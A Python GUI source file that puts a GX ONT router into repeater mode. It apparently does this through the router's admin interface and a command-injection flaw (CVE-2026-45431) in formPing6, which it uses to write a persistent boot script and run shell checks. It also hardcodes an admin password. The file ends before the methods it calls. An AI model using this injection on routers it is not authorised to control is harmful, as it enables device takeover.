"""
GX ONT / EARTH-2022 Repeater Setup Tool
=======================================
Simple GUI to put a compatible router into repeater / WISP (client-mode) mode
using the router's own web administration interface.

Workflow (all through the router's own web API):
1. Login to the router's admin page -- captcha is read automatically.
2. Site survey: GET /admin/wlsurvey.asp to list nearby 2.4 GHz networks
   (SSID, channel, encryption) straight from the router.
3. You pick the upstream SSID to repeat and type its password.
4. Apply Repeater Patch:
   - First, a harmless "echo" gate confirms the command injection still runs
     through /boaform/admin/formPing6. On CVE-2026-45431-patched firmware it
     does not, so the tool ABORTS before changing anything.
   - Write the boot hook to /var/config/run_customized_sdk.sh (persistent
     ubifs, executed by /etc/runsdk.sh at boot).  It keeps a4_enable=0 on
     wlan1-vxd and forces one re-association so the uplink joins in 3-address
     mode after every boot.
   - Disable the router DHCP server persistently: flash set DHCP_MODE 0,
     mib set DHCP_MODE 0, kill udhcpd; verified in MIB, flash and
     /var/config/config.xml with no udhcpd process running.
   - Configure MBSSIB index 5 as the client uplink with your upstream SSID +
     PSK (WPA2 AES-only, wlanDisabled=0) and commit to flash.
   - Submit the stock Basic Settings form (/boaform/admin/formWlanSetup,
     wlan_idx=1, repeaterEnabled=ON) -- this is what configures the universal
     repeater interface (wlan1-vxd) and restarts the radio.
   - Automatic LAN IP conflict handling: if the router's LAN IP is the subnet
     gateway IP (for example 192.168.1.1, which is also the main router's IP),
     pick a free high host in the same subnet (preferring 192.168.1.250) and
     change the router LAN IP through the stock LAN Interface form
     (/boaform/admin/formTcpipLanSetup), then update the GUI's Router IP to the
     new address.  Verified in MIB, flash, config.xml and br0.
   - Set a4_enable=0 on wlan1-vxd, wait until wlan1-vxd is UP/RUNNING,
     associated and bridged in br0 and can reach the upstream gateway, then
     verify the full state (FIXED) before reporting success.  Any failure is
     reported as an error, never as success.

Your router's own Wi-Fi name/password (MBSSIB index 0) are left unchanged.

Requirements:
- Python 3 (standard library only: tkinter, socket, urllib, http.client, re, threading, time)
- Router reachable at its admin IP
- Your PC must use the source IP the router expects for admin login

Usage:
1. Connect your PC to the router's LAN (Wi-Fi or Ethernet).
2. Run: python repeater_tool.py
3. Fill in Router IP, Username, Password, Your PC source IP.
4. Click "Scan Networks (Router site survey)" to list nearby networks from the
   router itself. Pick one (or type the SSID manually).
5. Enter the Upstream Password for the selected network.
6. Click "Apply Repeater Patch".
7. The router radio restarts briefly and your Wi-Fi may drop. The tool waits
   for wlan1-vxd to associate with the upstream AP and verifies the state.
8. Client devices must renew DHCP / reconnect to get an IP and gateway from
   the upstream router (the old lease pointed at this router's disabled DHCP).
9. Optional: reboot the router to confirm the boot hook keeps it working.

WARNING: This changes your router's network settings. You may lose Wi-Fi
briefly. Have physical access to the router if something goes wrong.
DO NOT run Apply on a router that is already working unless you intend to
reconfigure it.
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import socket
import urllib.parse
import http.client
import ipaddress
import html
import re
import threading
import time


# Boot hook written to /var/config/run_customized_sdk.sh (persistent ubifs).
# /etc/runsdk.sh runs it early in boot when PON_MODE=1.  It must never delay
# boot: all work happens in a background subshell.  The hook waits for the
# wlan1-vxd driver interface, keeps a4_enable=0, forces one re-association so
# the uplink joins in 3-address mode, then keeps a4_enable=0 for the session.
BOOT_HOOK_PATH = "/var/config/run_customized_sdk.sh"
BOOT_HOOK_LINES = [
    "#!/bin/sh",
    "(",
    "while [ ! -d /proc/wlan1-vxd ]; do /bin/usleep 500000; done",
    "route add default gw 192.168.1.1",
    "while true; do",
    "/bin/iwpriv wlan1-vxd set_mib a4_enable=0 >/dev/null 2>&1",
    'if grep -q "active: 1" /proc/wlan1-vxd/sta_info 2>/dev/null; then',
    "/bin/usleep 1000000",
    "/bin/iwpriv wlan1-vxd set_mib a4_enable=0 >/dev/null 2>&1",
    "/bin/iwpriv wlan1-vxd vxd_disassoc >/dev/null 2>&1",
    "break",
    "fi",
    "/bin/usleep 500000",
    "done",
    "while true; do",
    "/bin/iwpriv wlan1-vxd set_mib a4_enable=0 >/dev/null 2>&1",
    "/bin/usleep 500000",
    "done",
    ") </dev/null >/dev/null 2>&1 &",
]


def detect_local_ip(router_ip):
    """Return the local IP used to reach the router (no packets are sent)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        s.connect((router_ip, 80))
        local = s.getsockname()[0]
        s.close()
        return local
    except Exception:
        return ""


def local_ip_exists(ip):
    """Return True when ip is currently assigned to a local interface."""
    if not ip:
        return False
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.bind((ip, 0))
        finally:
            s.close()
        return True
    except OSError:
        return False


DEFAULT_ROUTER_IP = "192.168.1.1"


def local_ipv4_addresses():
    """Return all non-loopback IPv4 addresses currently assigned to this PC."""
    out = []
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ip = info[4][0]
            if (
                ip
                and ip not in out
                and not ip.startswith("127.")
                and not ip.startswith("169.254.")
            ):
                out.append(ip)
    except OSError:
        pass
    return out


def http_get_login_page(ip, src_ip="", timeout=2.0):
    """Fetch /admin/login.asp from ip, optionally bound to src_ip. None on failure."""
    conn = None
    try:
        # An IPv6 link-local host carries its own %zone (interface index); do
        # not bind an IPv4 source address to an IPv6 connection.
        source = (src_ip, 0) if (src_ip and ":" not in ip) else None
        conn = http.client.HTTPConnection(
            ip, 80, timeout=timeout, source_address=source,
        )
        conn.request(
            "GET", "/admin/login.asp",
            headers={"User-Agent": "Mozilla/5.0", "Connection": "close"},
        )
        resp = conn.getresponse()
        status = resp.status
        data = resp.read()
    except Exception:
        return None
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass
    if status == 200 and data:
        return data
    return None


def is_gx_login_page(data):
    """True when data is the GX router's captcha login page (not the main ONT)."""
    if not data:
        return False
    return (
        b"createcaptcha" in data.lower()
        and re.search(rb'code\s*=\s*"([^"]+)"', data) is not None
    )


def fetch_gx_login_page(ip, src_ip="", timeout=2.0):
    data = http_get_login_page(ip, src_ip, timeout=timeout)
    return data if is_gx_login_page(data) else None


def find_gx_source_for(ip, preferred_src="", timeout=2.0):
    """Return a local source IP from which ip serves the GX login page, or ''.

    The PC can have several interfaces in the same /24 (for example Ethernet to
    the main router and Wi-Fi to the GX router, both on 192.168.1.0/24).  When
    the GX is at its factory-default 192.168.1.1, the OS route may prefer the
    Ethernet interface; probing each local address finds the interface that
    actually reaches the GX.
    """
    if ":" in ip:
        # IPv6 link-local: the %zone in ip already selects the interface.
        return preferred_src if fetch_gx_login_page(ip, "", timeout=timeout) is not None else ""
    candidates = []
    if preferred_src and local_ip_exists(preferred_src):
        candidates.append(preferred_src)
    for local in local_ipv4_addresses():
        if local not in candidates:
            candidates.append(local)
    for src in candidates:
        if fetch_gx_login_page(ip, src, timeout=timeout) is not None:
            return src
    return ""


def find_gx_ipv6_admin(timeout=0.8):
    """Find a link-local IPv6 address (with %zone) serving the GX admin UI.

    The GX Realtek bridge answers on fe80::1.  When both the GX and the main
    router use IPv4 192.168.1.1, IPv4 ARP can resolve to the main router and
    hide the GX admin page; the IPv6 link-local address stays unique per MAC
    and is reachable through the same PC interface.  Wireless interfaces are
    probed first.
    """
    try:
        ifaces = socket.if_nameindex()
    except OSError:
        ifaces = []

    def score(name):
        low = (name or "").lower()
        if low.startswith(("wireless", "wlan", "wi-fi", "wifi", "wl")):
            return 0
        if low.startswith(("ethernet", "eth", "en")):
            return 2
        if "loopback" in low or "tunnel" in low or "iftype53" in low or low == "lo":
            return 9
        return 3

    for idx, name in sorted(ifaces, key=lambda it: score(it[1])):
        if score(name) >= 9:
            continue
        host = f"fe80::1%{idx}"
        try:
            if fetch_gx_login_page(host, "", timeout=timeout) is not None:
                return host
        except Exception:
            continue
    return ""


def resolve_reachable_gx_router(router_ip, src_ip, fallback_ips=(DEFAULT_ROUTER_IP,)):
    """Find the address where the GX admin UI currently answers.

    Returns (router_ip, src_ip, note).  If router_ip does not answer as a GX
    router from any local interface, try the factory-default address (usually
    192.168.1.1) so a stale Router IP field left behind by a factory reset does
    not make every operation time out.
    """
    src = find_gx_source_for(router_ip, src_ip, timeout=1.8)
    if src:
        note = ""
        if src != src_ip:
            note = (
                f"Using source IP {src} to reach the GX router at {router_ip} "
                f"(was {src_ip or '--'})."
            )
        return router_ip, src, note
    for fallback in fallback_ips:
        if not fallback or fallback == router_ip:
            continue
        fb_src = find_gx_source_for(fallback, src_ip, timeout=1.8)
        if fb_src:
            note = (
                f"Router did not answer as GX at {router_ip}; found the GX admin "
                f"page at {fallback} (factory-default address) from source IP {fb_src}. "
                f"Switching Router IP to {fallback}."
            )
            if fb_src != src_ip:
                note += f" Source IP {src_ip or '--'} -> {fb_src}."
            return fallback, fb_src, note
    # IPv4 may be unusable because the GX and main router both claim .1 and
    # ARP answers for the main router.  The GX admin UI is still reachable on
    # its unique IPv6 link-local address (fe80::1%<interface index>).
    v6 = find_gx_ipv6_admin()
    if v6:
        note = (
            f"Router did not answer as GX over IPv4 at {router_ip}; using the GX "
            f"admin interface over IPv6 link-local ({v6}) instead. IPv4 {router_ip} "
            "may be taken by the main router (LAN IP conflict)."
        )
        return v6, src_ip, note
    return router_ip, src_ip, ""


def js_encode_url_component(value):
    """Encode a form value exactly like the router's JS postTableEncrypt().

    encodeURIComponent() leaves ! ' ( ) * - . _ ~ unescaped; postTableEncrypt
    then replaces ! ' ( ) ~ with %21 %27 %28 %29 %7E and %20 with +.
    """
    out = urllib.parse.quote_plus(str(value), safe="~()*!.'-_")
    return (
        out.replace("!", "%21")
        .replace("'", "%27")
        .replace("(", "%28")
        .replace(")", "%29")
        .replace("~", "%7E")
    )


def shell_quote(value):
    """Quote a string for the router's /bin/sh."""
    return "'" + str(value).replace("'", "'\\''") + "'"


def _lan_network(lan_ip, lan_mask):
    """Return (IPv4Address, IPv4Network) for the router LAN, or None."""
    ip_txt = (lan_ip or "").strip()
    mask_txt = (lan_mask or "").strip() or "255.255.255.0"
    try:
        ip = ipaddress.IPv4Address(ip_txt)
        net = ipaddress.IPv4Network(f"{ip}/{mask_txt}", strict=False)
    except ValueError:
        return None
    if net.num_addresses < 4 or ip not in net:
        return None
    return ip, net


def lan_ip_conflicts_with_main(lan_ip, lan_mask):
    """True when the router LAN IP is the subnet's first usable host.

    Main routers almost always use the first host of the subnet (x.y.z.1).
    If the GX router also uses x.y.z.1, then after the repeater uplink joins
    the bridge both routers claim the same IP; the GX must move to another
    host in the same subnet.
    """
    parsed = _lan_network(lan_ip, lan_mask)
    if not parsed:
        return False
    ip, net = parsed
    return ip == net.network_address + 1


def main_router_ip_for(lan_ip, lan_mask):
    """Upstream/main-router IP used for reachability checks (subnet first host)."""
    parsed = _lan_network(lan_ip, lan_mask)
    if not parsed:
        return "192.168.1.1"
    _, net = parsed
    return str(net.network_address + 1)


def candidate_lan_ips(lan_ip, lan_mask):
    """Candidate replacement LAN IPs in the same subnet, best first.

    192.168.1.250 is the vendor's preconfigured non-conflicting address on
    this GX platform, so it is tried first, then .249 down to .200, then
    .254-.251.  The current IP and network/broadcast addresses are skipped.
    """
    parsed = _lan_network(lan_ip, lan_mask)
    if not parsed:
        return ["192.168.1.250"]
    ip, net = parsed
    prefix3 = ".".join(str(ip).split(".")[:3])
    out = []
    seen = set()
    for last in list(range(250, 199, -1)) + [254, 253, 252, 251]:
        txt = f"{prefix3}.{last}"
        try:
            cand = ipaddress.IPv4Address(txt)
        except ValueError:
            continue
        if (
            cand != ip
            and cand in net
            and cand != net.network_address
            and cand != net.broadcast_address
            and txt not in seen
        ):
            seen.add(txt)
            out.append(txt)
    if not out:
        # Small/non-/24 subnets may not contain x.y.z.250: walk down from the
        # top usable host instead.
        top = int(net.broadcast_address) - 1
        bottom = int(net.network_address) + 1
        for value in range(top, max(bottom - 1, top - 64), -1):
            cand = ipaddress.IPv4Address(value)
            txt = str(cand)
            if cand != ip and cand != net.network_address + 1 and txt not in seen:
                seen.add(txt)
                out.append(txt)
    return out


def _html_attr(tag, attr):
    """Return a decoded HTML attribute value from a tag, or None if absent."""
    m = re.search(
        r"(?<![\w-])" + re.escape(attr) + r"\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]*))",
        tag,
        re.I,
    )
    if not m:
        return None
    value = next((g for g in m.groups() if g is not None), "")
    return html.unescape(value)


def parse_tcpiplan_form(page_html):
    """Extract the submitted fields of the stock LAN Interface form.

    Returns an ordered list of (name, value) pairs exactly as the browser's
    postTableEncrypt() would serialize them (radio state after the page's JS
    init, selected options, clicked Apply Changes submit button, excluding
    postSecurityFlag which is computed from the serialized fields).
    """
    text = page_html or ""
    marker = text.find("formTcpipLanSetup")
    if marker < 0:
        return []
    form_start = text.rfind("<form", 0, marker)
    form_end = text.find("</form>", marker)
    if form_start < 0 or form_end < 0:
        return []
    form = text[form_start:form_end]

    # The page JS selects radio buttons after load, e.g.:
    #   document.tcpip.snoop[1].checked = true;
    radio_override = {}
    for m in re.finditer(
        r"document\.(?:tcpip|forms\[0\])\.(\w+)\[(\d+)\]\.checked\s*=\s*true",
        form,
    ):
        radio_override[(m.group(1), int(m.group(2)))] = True

    radio_index = {}
    fields = []
    tag_re = re.compile(r"<input\b[^>]*>|<select\b[^>]*>.*?</select>", re.I | re.S)
    for m in tag_re.finditer(form):
        tag = m.group(0)
        if tag[:7].lower() == "<select":
            name = _html_attr(tag, "name")
            if not name:
                continue
            body = tag[tag.find(">"):]
            options = []
            for om in re.finditer(r"<option\b[^>]*>", body, re.I | re.S):
                otag = om.group(0)
                oval = _html_attr(otag, "value")
                if oval is None:
                    continue
                options.append((oval, bool(re.search(r"\bselected\b", otag, re.I))))
            chosen = next((v for v, sel in options if sel), None)
            if chosen is None and options:
                chosen = options[0][0]
            if chosen:
                fields.append([name, chosen])
            continue

        name = _html_attr(tag, "name")
        if not name:
            continue
        itype = (_html_attr(tag, "type") or "text").lower()
        value = _html_attr(tag, "value")
        if value is None:
            value = ""
        if itype in ("radio", "checkbox"):
            idx = radio_index.get(name, 0)
            radio_index[name] = idx + 1
            if any(k[0] == name for k in radio_override):
                checked = radio_override.get((name, idx), False)
            else:
                checked = bool(re.search(r"\bchecked\b", tag, re.I))
            if checked:
                fields.append([name, value])
        elif itype in ("submit", "reset", "button", "image"):
            # saveChanges() sets save.isclick=1, so the submit button is
            # included in the checksum and in the browser's POST.
            if name == "save" and itype == "submit":
                fields.append([name, value])
        else:
            fields.append([name, value])
    return [(n, v) for n, v in fields if n != "postSecurityFlag"]


def build_lan_setup_post_body(fields, new_ip):
    """Serialize LAN Interface form fields for new_ip with postSecurityFlag."""
    serial = ""
    found_ip = False
    for name, value in fields:
        if name == "ip":
            value = new_ip
            found_ip = True
        enc_name = name.replace("[", "%5B").replace("]", "%5D")
        serial += f"{enc_name}={js_encode_url_component(value)}&"
    if not found_ip:
        raise ValueError("LAN Interface form has no 'ip' field")
    flag = RepeaterEngine._post_security_flag(serial)
    return serial + "postSecurityFlag=" + flag


def extract_value(raw):
    """Return the value part of router CLI output.

    Handles 'KEY=VALUE', 'key = value' and the two-line MIB form
    ('TABLE.5:' followed by 'ssid               = Kaithara').
    """
    lines = [ln.strip() for ln in (raw or "").splitlines() if ln.strip()]
    for ln in reversed(lines):
        if "=" in ln:
            return ln.split("=", 1)[1].strip()
    return lines[-1].strip() if lines else ""


def parse_a4_bytes(raw):
    """Return the hex bytes from `iwpriv wlan1-vxd get_mib a4_enable` output."""
    text = raw or ""
    idx = text.find("get_mib:")
    if idx >= 0:
        text = text[idx + len("get_mib:"):]
    return [h.lower() for h in re.findall(r"\b[0-9a-fA-F]{2}\b", text)]


def parse_link(raw):
    """Parse the grouped link-status injection into booleans.

    Expected sections separated by markers:
      (ifconfig wlan1-vxd; echo __STA__; head -4 /proc/wlan1-vxd/sta_info;
       echo __BR__; brctl show; echo __PING__; ping -c 1 -W 2 192.168.1.1;
       echo __A4__; iwpriv wlan1-vxd get_mib a4_enable)
    """
    text = raw or ""
    sta_i = text.find("__STA__")
    br_i = text.find("__BR__")
    ping_i = text.find("__PING__")
    a4_i = text.find("__A4__")

    def section(start_marker, end_marker):
        start = text.find(start_marker)
        if start < 0:
            return ""
        body_start = start + len(start_marker)
        end = text.find(end_marker, body_start)
        return text[body_start:end] if end > body_start else text[body_start:]

    ifc = text[:sta_i] if sta_i >= 0 else ""
    sta = section("__STA__", "__BR__")
    br = section("__BR__", "__PING__")
    ping_txt = section("__PING__", "__A4__")
    a4_txt = section("__A4__", "\x00")

    up = bool(re.search(r"UP\b[^\n]*\bRUNNING", ifc)) and "wlan1-vxd" in ifc
    active = bool(re.search(r"active:\s*1\b", sta))
    in_bridge = any("wlan1-vxd" in ln for ln in br.splitlines())
    m = re.search(r"(\d+)\s+packets received", ping_txt)
    ping_ok = bool(m) and int(m.group(1)) >= 1
    return {
        "up": up,
        "active": active,
        "in_bridge": in_bridge,
        "ping": ping_ok,
        "ifconfig": ifc.strip(),
        "sta": sta.strip(),
        "a4_bytes": parse_a4_bytes(a4_txt) if a4_txt else [],
    }


def summarize_state(results):
    """Derive FIXED / NOT FIXED and individual flags from read-only results."""
    rep_mib = extract_value(results.get("repeater_mib", ""))
    rep_flash = extract_value(results.get("repeater_flash", ""))
    repeater_ok = (rep_mib == "1") and (rep_flash == "1")

    lan_ip = extract_value(results.get("lan_ip", ""))
    lan_subnet = extract_value(results.get("lan_subnet", "")) or "255.255.255.0"
    lan_conflict = lan_ip_conflicts_with_main(lan_ip, lan_subnet)
    upstream_gateway = (
        results.get("upstream_gateway")
        or main_router_ip_for(lan_ip, lan_subnet)
    )

    uplink_disabled = extract_value(results.get("uplink_disabled", ""))
    uplink_enabled = (uplink_disabled == "0")

    uplink_mode = extract_value(results.get("uplink_mode", ""))
    uplink_ssid = extract_value(results.get("uplink_ssid", ""))
    uplink_ok = (
        (uplink_mode == "1")
        and bool(uplink_ssid)
        and uplink_ssid.lower() not in ("", "ssid")
    )

    a4_bytes = parse_a4_bytes(results.get("a4_enable", ""))
    a4_off = len(a4_bytes) >= 4 and all(b == "00" for b in a4_bytes[:4])

    link = parse_link(results.get("link", ""))
    link_ok = link["up"] and link["active"] and link["in_bridge"]

    default_route = extract_value(results.get("default_route", ""))
    default_route_ok = default_route == "192.168.1.1"

    internet = results.get("internet", {}) or {}
    internet_ok = bool(internet.get("ok"))

    dhcp_mib = extract_value(results.get("dhcp_mode", ""))
    dhcp_flash = extract_value(results.get("dhcp_flash", ""))
    xml_vals = re.findall(
        r'Name\s*=\s*["\']DHCP_MODE["\'][^>]*Value\s*=\s*["\']([^"\']*)["\']',
        results.get("config_xml", ""),
    )
    dhcp_xml_ok = bool(xml_vals) and set(xml_vals) == {"0"}
    no_udhcpd = "udhcpd" not in results.get("udhcpd", "").lower()
    dhcp_off = (
        (dhcp_mib == "0") and (dhcp_flash == "0") and dhcp_xml_ok and no_udhcpd
    )

    hook_lines = [ln.strip() for ln in results.get("hook_file", "").splitlines()]
    hook_ok = all((ln in hook_lines) for ln in BOOT_HOOK_LINES)
    hook_running = "run_customized_sdk" in results.get("hook_proc", "")

    missing = []
    if not repeater_ok:
        missing.append(
            f"REPEATER_ENABLED2 not 1 in MIB+flash (mib={rep_mib or '--'}, flash={rep_flash or '--'})"
        )
    if lan_conflict:
        missing.append(
            f"router LAN IP {lan_ip} conflicts with the main router (both use the subnet gateway IP); "
            "it will be changed automatically on Apply"
        )
    if not uplink_enabled:
        missing.append(f"uplink wlanDisabled={uplink_disabled or '--'} (must be 0)")
    if not uplink_ok:
        missing.append(
            f"uplink idx5 not active (wlanMode={uplink_mode or '--'}, ssid={uplink_ssid or '--'})"
        )
    if not a4_off:
        missing.append("a4_enable is not 00 00 00 00")
    if not link_ok:
        missing.append(
            f"wlan1-vxd link not ready (up={link['up']}, associated={link['active']}, in_br0={link['in_bridge']})"
        )
    if not dhcp_off:
        missing.append(
            "DHCP server not fully disabled "
            f"(mib={dhcp_mib or '--'}, flash={dhcp_flash or '--'}, "
            f"config.xml={'0' if dhcp_xml_ok else '?'}, udhcpd={'stopped' if no_udhcpd else 'RUNNING'})"
        )

    return {
        "fixed": not missing,
        "missing": missing,
        "missing_text": "; ".join(missing),
        "repeater_ok": repeater_ok,
        "rep_mib": rep_mib,
        "rep_flash": rep_flash,
        "lan_ip": lan_ip,
        "lan_subnet": lan_subnet,
        "lan_conflict": lan_conflict,
        "upstream_gateway": upstream_gateway,
        "uplink_enabled": uplink_enabled,
        "uplink_disabled": uplink_disabled,
        "uplink_ok": uplink_ok,
        "uplink_mode": uplink_mode,
        "uplink_ssid": uplink_ssid,
        "a4_off": a4_off,
        "a4_bytes": a4_bytes,
        "link": link,
        "link_ok": link_ok,
        "link_net_ok": link_ok and link["ping"],
        "default_route_ok": default_route_ok,
        "internet_ok": internet_ok,
        "dhcp_off": dhcp_off,
        "dhcp_mib": dhcp_mib,
        "dhcp_flash": dhcp_flash,
        "dhcp_xml_ok": dhcp_xml_ok,
        "no_udhcpd": no_udhcpd,
        "hook_ok": hook_ok,
        "hook_running": hook_running,
    }


class RepeaterTool(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("GX ONT Repeater Setup Tool")
        self.geometry("820x680")
        self.resizable(True, True)

        router_default = "192.168.1.250"
        self.defaults = {
            "router_ip": router_default,
            "router_user": "admin",
            "router_pass": "B43D0810AEF0",
            # DHCP can change the PC's address; ask the OS which local IP
            # actually routes to the router instead of hardcoding a stale one.
            "source_ip": detect_local_ip(router_default),
            "upstream_ssid": "",
            "upstream_psk": "",
        }

        self._dpi_awareness()
        self._build_ui()
        self._op_active = False
        self._action_buttons = [
            self.btn_scan,
            self.btn_state,
            self.btn_factory_reset,
            self.btn_intent,
            self.btn_apply,
        ]
        self.log("Ready. Captcha is auto-read from the router login page.")
        self.log("Use 'Scan Networks (Router site survey)' to list nearby 2.4 GHz networks.")
        self.log("Survey results come from the router itself (GET /admin/wlsurvey.asp).")

    # ------------------------------------------------------------------ UI
    def _dpi_awareness(self):
        try:
            from ctypes import windll
            windll.shcore.SetProcessDpiAwareness(1)
        except Exception:
            pass

    def _build_ui(self):
        pad = {"padx": 8, "pady": 4}

        # --- Router connection ---
        f = ttk.LabelFrame(self, text="Router Connection")
        f.pack(fill="x", **pad)

        ttk.Label(f, text="Router IP:").grid(row=0, column=0, sticky="e", **pad)
        self.ent_router_ip = ttk.Entry(f, width=20)
        self.ent_router_ip.insert(0, self.defaults["router_ip"])
        self.ent_router_ip.grid(row=0, column=1, sticky="w", **pad)

        ttk.Label(f, text="Username:").grid(row=0, column=2, sticky="e", **pad)
        self.ent_user = ttk.Entry(f, width=15)
        self.ent_user.insert(0, self.defaults["router_user"])
        self.ent_user.grid(row=0, column=3, sticky="w", **pad)

        ttk.Label(f, text="Password:").grid(row=1, column=0, sticky="e", **pad)
        self.ent_pass = ttk.Entry(f, width=15, show="*")
        self.ent_pass.insert(0, self.defaults["router_pass"])
        self.ent_pass.grid(row=1, column=1, sticky="w", **pad)

        ttk.Label(f, text="Your PC source IP:").grid(row=1, column=2, sticky="e", **pad)
        self.ent_src_ip = ttk.Entry(f, width=15)
        self.ent_src_ip.insert(0, self.defaults["source_ip"])
        self.ent_src_ip.grid(row=1, column=3, sticky="w", **pad)

        btn_detect = ttk.Button(f, text="Detect my IP", command=self.detect_my_ip)
        btn_detect.grid(row=2, column=3, sticky="w", padx=8, pady=2)
        ttk.Label(
            f, text="(the IP the router expects admin from)",
            font=("TkDefaultFont", 8),
        ).grid(row=2, column=2, sticky="w", padx=8, pady=2)

        # --- Site survey (router's own) ---
        f2 = ttk.LabelFrame(self, text="Site Survey (router's own 2.4 GHz scan)")
        f2.pack(fill="x", **pad)

        self.btn_scan = ttk.Button(f2, text="Scan Networks (Router)", command=self.scan_networks)
        self.btn_scan.grid(row=0, column=0, padx=8, pady=6)

        ttk.Label(f2, text="Upstream SSID:").grid(row=0, column=1, sticky="e", padx=8)
        self.ent_up_ssid = ttk.Entry(f2, width=32)
        self.ent_up_ssid.insert(0, self.defaults["upstream_ssid"])
        self.ent_up_ssid.grid(row=0, column=2, sticky="w", padx=8)

        ttk.Label(f2, text="Upstream Password:").grid(row=1, column=1, sticky="e", padx=8)
        self.ent_up_psk = ttk.Entry(f2, width=32, show="*")
        self.ent_up_psk.insert(0, self.defaults["upstream_psk"])
        self.ent_up_psk.grid(row=1, column=2, sticky="w", padx=8)

        # Discovered networks list
        ttk.Label(f2, text="Discovered:").grid(row=2, column=0, sticky="ne", padx=8, pady=2)
        self.survey_list = tk.Listbox(f2, height=5, width=60)
        self.survey_list.grid(row=2, column=1, columnspan=2, sticky="we", padx=8, pady=4)
        self.survey_list.bind("<<ListboxSelect>>", self._on_survey_select)
        self.survey_networks = []  # list of (ssid, bssid, channel, encrypt)

        ttk.Label(
            f2, text="Pick a network from the list, or type the SSID manually.",
            font=("TkDefaultFont", 8),
        ).grid(row=3, column=1, columnspan=2, sticky="w", padx=8, pady=1)

        # --- Safe state check (read-only) ---
        f3 = ttk.LabelFrame(self, text="Read-only state check (does not change the router)")
        f3.pack(fill="x", **pad)
        self.btn_state = ttk.Button(f3, text="Check current repeater state", command=self.check_state_threaded)
        self.btn_state.pack(side="left", padx=8, pady=6)
        ttk.Label(
            f3, text="Reads repeater flag, a4_enable, uplink idx5, wlan1-vxd link, DHCP mode, boot hook (safe, no changes).",
            font=("TkDefaultFont", 8),
        ).pack(side="left", padx=8, pady=6)

        # Status indicators shown in UI (not just log)
        self.state_status = tk.StringVar(value="Status: not checked")
        self.state_repeater = tk.StringVar(value="Repeater: --")
        self.state_a4 = tk.StringVar(value="a4_enable: --")
        self.state_uplink = tk.StringVar(value="Uplink: --")
        self.state_link = tk.StringVar(value="Link: --")
        self.state_dhcp = tk.StringVar(value="DHCP: --")
        self.state_hook = tk.StringVar(value="Boot hook: --")
        self.state_lan = tk.StringVar(value="LAN IP: --")
        self.state_internet = tk.StringVar(value="Internet: --")
        self.state_route = tk.StringVar(value="Default route: --")

        f3r1 = ttk.Frame(f3)
        f3r1.pack(fill="x", padx=8, pady=(0, 2))
        ttk.Label(f3r1, textvariable=self.state_status, font=("TkDefaultFont", 9, "bold")).pack(side="left", padx=(0, 12))
        ttk.Label(f3r1, textvariable=self.state_repeater, font=("TkDefaultFont", 8)).pack(side="left", padx=4)
        ttk.Label(f3r1, textvariable=self.state_hook, font=("TkDefaultFont", 8)).pack(side="left", padx=4)

        f3r2 = ttk.Frame(f3)
        f3r2.pack(fill="x", padx=8, pady=(0, 2))
        ttk.Label(f3r2, textvariable=self.state_a4, font=("TkDefaultFont", 8)).pack(side="left", padx=(0, 16))
        ttk.Label(f3r2, textvariable=self.state_uplink, font=("TkDefaultFont", 8)).pack(side="left", padx=4)

        f3r3 = ttk.Frame(f3)
        f3r3.pack(fill="x", padx=8, pady=(0, 4))
        ttk.Label(f3r3, textvariable=self.state_link, font=("TkDefaultFont", 8)).pack(side="left", padx=(0, 16))
        ttk.Label(f3r3, textvariable=self.state_dhcp, font=("TkDefaultFont", 8)).pack(side="left", padx=4)

        f3r4 = ttk.Frame(f3)
        f3r4.pack(fill="x", padx=8, pady=(0, 4))
        ttk.Label(f3r4, textvariable=self.state_lan, font=("TkDefaultFont", 8)).pack(side="left", padx=(0, 16))
        ttk.Label(f3r4, textvariable=self.state_route, font=("TkDefaultFont", 8)).pack(side="left", padx=(0, 16))

        f3r5 = ttk.Frame(f3)
        f3r5.pack(fill="x", padx=8, pady=(0, 4))
        ttk.Label(f3r5, textvariable=self.state_internet, font=("TkDefaultFont", 8, "bold")).pack(side="left", padx=(0, 16))

        # Factory reset button on its own row (destructive - needs confirmation)
        f3b = ttk.Frame(f3)
        f3b.pack(fill="x", padx=8, pady=(4, 6))
        self.btn_factory_reset = ttk.Button(f3b, text="Factory Reset Router", command=self.factory_reset_confirm)
        self.btn_factory_reset.pack(side="left", padx=(0, 8))
        ttk.Label(
            f3b, text="(wipes all settings, reboots)",
            font=("TkDefaultFont", 7),
            foreground="red",
        ).pack(side="left")

        # Intent check / pre-flight button
        f3c = ttk.Frame(f3)
        f3c.pack(fill="x", padx=8, pady=(4, 6))
        self.btn_intent = ttk.Button(f3c, text="Intent Check (Pre-Flight)", command=self.intent_check_threaded)
        self.btn_intent.pack(side="left", padx=(0, 8))
        ttk.Label(
            f3c, text="checks if patch is needed and router is patchable",
            font=("TkDefaultFont", 7),
        ).pack(side="left")

        self.intent_status = tk.StringVar(value="Intent: not checked")
        ttk.Label(f3c, textvariable=self.intent_status, font=("TkDefaultFont", 9, "bold")).pack(side="left", padx=8, pady=2)

        # --- Action buttons ---
        f4 = ttk.Frame(self)
        f4.pack(fill="x", **pad)

        self.btn_apply = ttk.Button(
            f4, text="Apply Repeater Patch", command=self.apply_patch_threaded
        )
        self.btn_apply.pack(side="left", padx=8, pady=8)

        btn_clear = ttk.Button(f4, text="Clear Log", command=self.clear_log)
        btn_clear.pack(side="left", padx=8, pady=8)

        # --- Log ---
        f5 = ttk.LabelFrame(self, text="Log")
        f5.pack(fill="both", expand=True, **pad)
        self.log_txt = scrolledtext.ScrolledText(f5, height=14, wrap="word")
        self.log_txt.pack(fill="both", expand=True, padx=6, pady=6)

        # --- Status ---
        self.status = tk.StringVar(value="Idle")
        ttk.Label(
            self, textvariable=self.status, relief="sunken", anchor="w"
        ).pack(fill="x", padx=4, pady=2)

    # ------------------------------------------------------------------ log
    def log(self, msg):
        if threading.current_thread() is not threading.main_thread():
            # Worker threads must not touch Tk widgets directly; queue the
            # line on the Tk event loop so lines stay ordered and complete.
            try:
                self.after(0, self.log, msg)
            except Exception:
                pass
            return
        self.log_txt.insert("end", msg + "\n")
        self.log_txt.see("end")
        self.update_idletasks()

